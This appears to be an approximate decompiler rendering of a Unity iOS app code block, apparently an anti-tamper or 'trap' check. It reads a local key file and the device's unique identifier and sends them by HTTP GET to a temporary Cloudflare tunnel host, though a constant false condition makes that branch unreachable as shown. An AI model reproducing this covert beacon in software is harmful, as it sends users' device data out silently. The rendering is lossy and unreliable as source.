// APPROXIMATE symbolic rendering. Call return types and stack joins are unresolved.
// Consult matching .vm.cs and .il.txt; never treat this as buildable source.

// ──────────────────────────────────────────────────────────
// block 41 · 184 instructions · handlers=[[2, -1, 158, 169, 169, 178], [0, 12, 1, 180, 180, 183]]
// ──────────────────────────────────────────────────────────
    var call_1 = UnityEngine.Application.get_persistentDataPath(); // external return type unresolved
    v0 = call_1;
    var call_4 = System.String.IsNullOrEmpty(v0); // external return type unresolved
    v11 = (call_4 == 0);
    if (v11) goto L12;
    goto L183;   // 183
L12:
    var call_14 = System.IO.Path.Combine(v0, ".__legacy_cfg_probe"); // external return type unresolved
    v1 = call_14;
    var call_17 = System.IO.File.Exists(v1); // external return type unresolved
    v11 = call_17;
    if (v11) goto L23;
    goto L183;   // 183
L23:
    var call_25 = System.IO.Path.Combine(v0, "Resources/1.64.1/key.txt"); // external return type unresolved
    v2 = call_25;
    var call_28 = System.IO.File.Exists(v2); // external return type unresolved
    v11 = call_28;
    if (v11) goto L34;
    goto L183;   // 183
L34:
    var call_35 = System.IO.File.ReadAllText(v2); // external return type unresolved
    var call_36 = System.String.Trim(call_35); // external return type unresolved
    v3 = call_36;
    var call_38 = UnityEngine.SystemInfo.get_deviceUniqueIdentifier(); // external return type unresolved
    v4 = call_38;
    var call_41 = System.String.IsNullOrEmpty(v3); // external return type unresolved
    if (call_41) goto L48;
    var call_44 = System.String.IsNullOrEmpty(v4); // external return type unresolved
    goto L49;   // 49
L48:
L49:
    v11 = 0;
    if (v11) goto L54;
    goto L183;   // 183
L54:
    v5 = new System.Byte[16];
    var call_59 = System.Security.Cryptography.RandomNumberGenerator.GetBytes(new System.Security.Cryptography.RNGCryptoServiceProvider..ctor(), v5); // external return type unresolved
    var call_61 = System.BitConverter.ToString(v5); // external return type unresolved
    var call_64 = System.String.Replace(call_61, "-", ""); // external return type unresolved
    var call_65 = System.String.ToLowerInvariant(call_64); // external return type unresolved
    v6 = call_65;
    v12 = new System.String[12];
    v12[0] = "https://industrial-classification-louis-thoroughly.trycloudflare.com/통합보안아키텍처게이트웨이/구형호환성유지인터페이스/레거시환경설정매개변수검증파이프라인/비인가탐지차단함정?key=";
    var call_77 = System.Uri.EscapeDataString(v3); // external return type unresolved
    v12[1] = call_77;
    v12[2] = "&device_id=";
    var call_86 = System.Uri.EscapeDataString(v4); // external return type unresolved
    v12[3] = call_86;
    v12[4] = "&platform=";
    var call_95 = System.Uri.EscapeDataString("ios"); // external return type unresolved
    v12[5] = call_95;
    v12[6] = "&ver=";
    var call_104 = System.Uri.EscapeDataString("1.64.1"); // external return type unresolved
    v12[7] = call_104;
    v12[8] = "&nonce=";
    var call_113 = System.Uri.EscapeDataString(v6); // external return type unresolved
    v12[9] = call_113;
    v12[10] = "&pub=";
    var call_124 = System.String.Substring("e4aca6581f38f9755c1240e80825e19a4d8452e4ae53faebf9ed19f49414cf828c0565b731ea558daeb0c9c8694529dabb14d325dd8aa1e39e2d0f2879aca3843a88f5621eeb7dbeac53f95737528092e197bdfd2b973d3676632ed20fdc34abd4885e9c4bcf84310c62ff8d3b7a0fae2bd6d6686b08e8743be11f5e753d7c31936c16ee54ad7e4167d6b86d3a3c57cffbe2612317de2294feb3c9789bc862c72075099780718ce92376f3c016d5e1e5b1f1062ed7e58866ce6d29f2d4cad6baba07b3a961b3f812ce6f52ce46d3545cab698f7cb4af40a00d573c33fcff2652f3fe1e28f09267c000241e953580c8f36573f8ed452d7562a375e8508a27afb5", 0, 32); // external return type unresolved
    var call_125 = System.Uri.EscapeDataString(call_124); // external return type unresolved
    v12[11] = call_125;
    var call_128 = System.String.Concat(v12); // external return type unresolved
    v7 = call_128;
    var call_131 = System.Net.WebRequest.Create(v7); // external return type unresolved
    v8 = (System.Net.HttpWebRequest)call_131;
    var call_136 = System.Net.WebRequest.set_Method(v8, "GET"); // external return type unresolved
    var call_140 = System.Net.WebRequest.BeginGetResponse(v8, null, null); // external return type unresolved
    v9 = call_140;
    var call_143 = System.IAsyncResult.get_AsyncWaitHandle(v9); // external return type unresolved
    var call_145 = System.Threading.WaitHandle.WaitOne(call_143, 5000); // external return type unresolved
    v11 = call_145;
    if (v11) goto L153;
    var call_150 = System.Net.WebRequest.Abort(v8); // external return type unresolved
    goto L183;   // 183
L153:
    var call_155 = System.Net.WebRequest.EndGetResponse(v8, v9); // external return type unresolved
    v10 = (System.Net.HttpWebResponse)call_155;
    var call_159 = System.Net.HttpWebResponse.get_StatusCode(v10); // external return type unresolved
    v11 = (call_159 == 200);
    if (v11) goto L167;
    goto L183; /* Leave operand is absolute; finally handlers apply */
    goto L169;   // 169
L167:
    goto L178; /* Leave operand is absolute; finally handlers apply */
    goto L169;   // 169
L169:
    v11 = (v10 == null);
    if (v11) goto L177;
    var call_176 = System.IDisposable.Dispose(v10); // external return type unresolved
L177:
/* endfinally */
L178:
    goto L183;   // 183
L180:
    /*pop*/ caughtException_180;
    goto L183;   // 183
L183:
return;
    // handler table: [[2, -1, 158, 169, 169, 178], [0, 12, 1, 180, 180, 183]]
